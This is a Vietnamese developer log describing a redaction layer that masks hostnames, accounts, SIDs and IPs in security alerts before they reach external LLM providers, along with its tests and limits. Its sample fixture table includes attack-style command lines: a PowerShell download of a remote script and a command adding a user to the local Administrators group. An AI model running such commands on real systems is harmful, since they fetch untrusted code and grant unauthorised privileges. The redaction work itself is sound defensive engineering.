# Tuần 8, ngày 1: che danh tính trước khi gửi cho provider LLM

[Kế hoạch tuần 8](ke-hoach-tuan-8.md), mục 1.3. Dữ liệu gửi DeepSeek được xử lý ở Trung Quốc ([threat model](threat-model.md), mục 3 và T15). Vì vậy, bước này phải xong trước khi bất kỳ log lab nào được gửi đi.

## 1. Vị trí trong luồng xử lý

```text
POST /triage?mode=llm
  ├─ fetch_context (Splunk, dùng giá trị gốc: truy vấn chạy cục bộ)
  ├─ redact(alert, enrichment)   ← mới, ai-service/redaction.py
  │    └─ alert và dòng ctx-n đã che, bảng ánh xạ chỉ nằm trong bộ nhớ (hoặc .local/)
  ├─ build_messages + provider   ← chỉ thấy bản đã che
  ├─ kiểm tra bằng chứng         ← trên bản đã che
  └─ restore                     ← trả giá trị gốc trong báo cáo cho người phân tích
```

- **Khi nào bật.** Với provider thật (`deepseek`, `gemini`, `openai`), bước che luôn bật, kể cả khi đặt `LLM_REDACT=false`. Với mock, bước che chỉ chạy khi `LLM_REDACT=true`, để demo và test thấy được bản che. Khi tắt, mock giữ nguyên đầu ra tuần 6/7.
- **Không gửi khi không che được.** Request không được gửi và dịch vụ trả `503 LLM_UNAVAILABLE` khi:
  - `LLM_REDACT_NAMES_FILE` được đặt nhưng file không tồn tại hoặc sai định dạng;
  - `LLM_REDACT_MAP_FILE` nằm ngoài `.local/`.
- **Hợp đồng đầu ra không đổi.** Bằng chứng được đối chiếu với đúng dữ liệu model đã thấy. Sau khi đạt, `value` của từng bằng chứng được lấy lại từ payload hoặc dòng ngữ cảnh gốc. Token trong `summary` và `next_steps` được thay ngược. Token mà dịch vụ không cấp (ví dụ model tự viết `HOST-99`) được giữ nguyên.

## 2. Quy tắc che

| Loại | Nhận ra từ | Token | Giữ nguyên |
|---|---|---|---|
| Máy | Field `host`, `ComputerName`, `WorkstationName`, … Tên ngắn của FQDN. Tài khoản máy `X$` | `HOST-n` (`HOST-n$`) | – |
| Tài khoản | Field `User`, `SubjectUserName`, `TargetUserName`, `SourceUser`, … Các dạng `DOMAIN\user`, `user@domain`, `MÁY\user` | `USER-n` (theo tên, không phân biệt hoa thường) | `NT AUTHORITY\*`, `NT SERVICE\*`, `SYSTEM`, `LOCAL SERVICE`, `NETWORK SERVICE`, … |
| Thư mục profile | `C:\Users\<tên>\`, `c$\Users\<tên>\`, `Documents and Settings` | `C:\Users\USER-n\` | `Public`, `Default`, `Default User`, `All Users` |
| Miền | Phần miền của tài khoản, field `TargetDomainName`, … | `DOMAIN-n` (miền trùng tên máy thì dùng `HOST-n`) | Miền dựng sẵn ở trên |
| SID miền | `S-1-5-21-…` ở bất kỳ đâu | `SID-n` | SID dựng sẵn (`S-1-5-18`, …) |
| IP | IPv4 ở bất kỳ đâu. IPv4/IPv6 trong field IP (`src_ip`, `DestinationIp`, `IpAddress`, …) | `IP-n` | Loopback, `0.0.0.0`, multicast, broadcast |

Cách làm:

1. **Học tên** từ field có cấu trúc của cả payload và mọi dòng `ctx-n`, sau đó từ thư mục profile.
2. **Thay trong một lượt regex** trên mọi chuỗi. Nhờ vậy, tên máy trong UNC `\\HOST\c$` hay tên user trong `CommandLine` cũng bị thay.
3. **Ánh xạ nhất quán.** Một bảng cho cả payload và ngữ cảnh, không phân biệt hoa thường. Số thứ tự đi theo thứ tự gặp: field có cấu trúc trước, chuỗi tự do sau.
4. **Giá trị bị cắt ở 512 ký tự.** Một dòng Splunk bị cắt có thể kết thúc bằng một phần tên (`\\WKS-HANO`). Đoạn cuối đó, nếu dài từ 3 ký tự, vẫn được gán vào token của tên đầy đủ.
5. **Không đụng token có sẵn trong log.** Nếu log đã chứa chuỗi kiểu `HOST-1`, số thứ tự bắt đầu sau số lớn nhất đã có. Khi khôi phục, chuỗi đó không bị đổi.

**Ví dụ** (fixture giả trong test, không phải dữ liệu lab):

| Field | Gốc | Gửi cho provider |
|---|---|---|
| `host` | `WKS-HANOI-07` | `HOST-1` |
| `User` (4104) | `SID:S-1-5-21-1111111111-…-1104` | `SID:SID-1` |
| `CommandLine` | `iwr http://10.20.30.40/a.ps1 -OutFile C:\Users\tran.binh\…; Copy-Item \\WKS-HANOI-07\c$\Users\tran.binh\x.txt C:\Users\Public\x.txt` | `iwr http://IP-2/a.ps1 -OutFile C:\Users\USER-1\…; Copy-Item \\HOST-1\c$\Users\USER-1\x.txt C:\Users\Public\x.txt` |
| `ctx-1.User` | `ACME\tran.binh` | `USER-1` |
| `ctx-3.CommandLine` | `net localgroup Administrators ACME\le.chi /add & ping 127.0.0.1 & dir \\FS-HAIPHONG-02\share` | `net localgroup Administrators USER-2 /add & ping 127.0.0.1 & dir \\FS-HAIPHONG-02\share` |

Dòng cuối cho thấy giới hạn chính: `FS-HAIPHONG-02` chỉ xuất hiện trong `CommandLine`, không nằm trong field nào, nên **không bị che**. Muốn che thì phải khai báo tên đó trong file tên (mục 3).

## 3. Cấu hình

| Biến | Ý nghĩa |
|---|---|
| `LLM_REDACT` | `true` để che cả với mock. Provider thật luôn bị che |
| `LLM_REDACT_NAMES_FILE` | JSON `{"hosts": [], "users": [], "domains": [], "ips": []}`. Đây là các tên cần che dù không có trong field nào. Mặc định đọc `.local/redact-names.json` nếu file tồn tại |
| `LLM_REDACT_MAP_FILE` | Ghi thêm mỗi alert một dòng JSONL `{event_key, map}`. Bắt buộc nằm trong `.local/`, ngoài git |

## 4. Kiểm thử

`tests/test_week8_redaction.py` có 26 test, chạy offline với Splunk giả và provider giả. Request được ghi lại đúng như lúc gửi đi.

- **Tiêu chí 1: không còn giá trị gốc nào trong request.** Tìm từng giá trị gốc (máy, miền, 2 user, SID, một phần SID, IPv4, IPv6) trong body JSON, ở cả dạng có escape và không escape, không phân biệt hoa thường. Test chạy cho 3 trường hợp: có ngữ cảnh, không ngữ cảnh, và `LLM_REDACT=false` với DeepSeek.
- **Tiêu chí 2: bằng chứng hợp lệ trên bản che vẫn được chấp nhận.** Provider giả dẫn `host` và `CommandLine` từ payload, cùng `User` của `ctx-1`, tất cả lấy đúng từ request đã che. Kết quả: 200, và báo cáo trả về giá trị gốc ở cả bằng chứng, summary và next_steps.
- **Bằng chứng dùng giá trị gốc bị từ chối** (`502 LLM_SCHEMA_MISMATCH`), vì model không thể đã thấy giá trị đó.
- **Không gửi khi lỗi cấu hình:** file tên thiếu hoặc sai định dạng, file ánh xạ ngoài `.local/`. Cả ba ca đều trả 503 và provider không được gọi lần nào.
- **Ca biên:** giá trị bị cắt (tên máy và thư mục profile), token có sẵn trong log, tài khoản máy `X$`, tài khoản cục bộ `MÁY\user`, khác hoa thường, FQDN, `::ffff:IPv4`, giá trị thiếu và giá trị không phải chuỗi, `missing_context` không đổi sau khi che.

**Kiểm tra đột biến** (làm hỏng từng phần, chạy lại 26 test):

| Đột biến | Số test thất bại |
|---|---|
| Bộ che không thay gì | 17 |
| Bỏ bước che, kiểm tra bằng chứng trên dữ liệu gốc | 13 |
| Bỏ xử lý giá trị bị cắt | 2 |
| Không khôi phục báo cáo | 2 |
| Không né token có sẵn trong log | 1 |

**Hồi quy:**

- 120 test tuần 6–7 đều đạt.
- `export_week6_demo.py --check` báo `unchanged`, `export_week7_demo.py --check` báo `PASS`.
- Toàn bộ bộ test trên Windows: 567 test, có 24 lỗi ở nhóm test tuần 5 và lateral-runner. Nhóm này không import code dịch vụ, và vẫn lỗi khi gỡ thay đổi hôm nay (chạy lại 4 module: 3 failure, 5 error). Đây là lỗi có sẵn của môi trường Windows. CI chạy trên Ubuntu.

## 5. Giới hạn

- Bộ che chỉ biết những tên đã học được (mục 2). Tên máy khác hoặc user chỉ xuất hiện trong `CommandLine` (`/user:bob`, `\\FS-02\share`) sẽ lọt nếu không có trong file tên.
- IPv6 trong chuỗi tự do chưa được nhận ra. IPv6 chỉ bị che khi nằm trong field IP.
- Nội dung lệnh, script block và tên file vẫn được gửi đi. Đó là dữ liệu model cần để phân loại. Báo cáo đánh giá phải ghi rõ điều này.
- **Sửa ngày 2026-12-05:** `-` và `_` giờ là ranh giới từ. Trước đó, tên dính vào chuỗi khác (`Task-<miền>`, mã run chứa tên máy) không được che, và chốt chặn rò rỉ của runner dùng cùng quy tắc nên không bắt được. Trên 189 alert tuning, bản sửa làm đổi message của 4 alert.
- Che tên có thể che thừa. Ví dụ, user tên `admin` sẽ làm mọi từ `admin` đứng riêng thành `USER-n`. Che thừa không làm lộ dữ liệu, nhưng có thể làm model thấy ít thông tin hơn. B và B- chịu cùng ảnh hưởng này.
- `Administrator` bị che như mọi tài khoản khác, theo đúng kế hoạch. Tín hiệu quyền cao vẫn còn qua `IntegrityLevel`.

## 6. Việc tiếp theo

1. Trước khi gửi log lab đầu tiên: tạo `.local/redact-names.json` gồm tên các máy, miền và tài khoản lab. Chạy kiểm tra "không còn giá trị gốc" trên các request thật của tập tuning (ngày 3).
2. Phần còn lại của ngày 1 nằm ở [protocol đánh giá tuần 8](week8-eval-protocol.md):
   - lược đồ `splits.csv` (mỗi run một dòng) và `ground_truth.csv` (mỗi alert một dòng);
   - quy tắc gán nhãn, bảng severity/MITRE theo kịch bản;
   - rubric 4 tiêu chí;
   - tiêu chí kết luận C1–C3 có ngưỡng số.

   `evaluation/check_labels.py` kiểm tra hai file CSV, có 13 test trong `tests/test_week8_labels.py`. Hai file CSV sẽ được tạo ở ngày 3 cùng dữ liệu tuning. Protocol chung không cho tạo bảng rỗng.
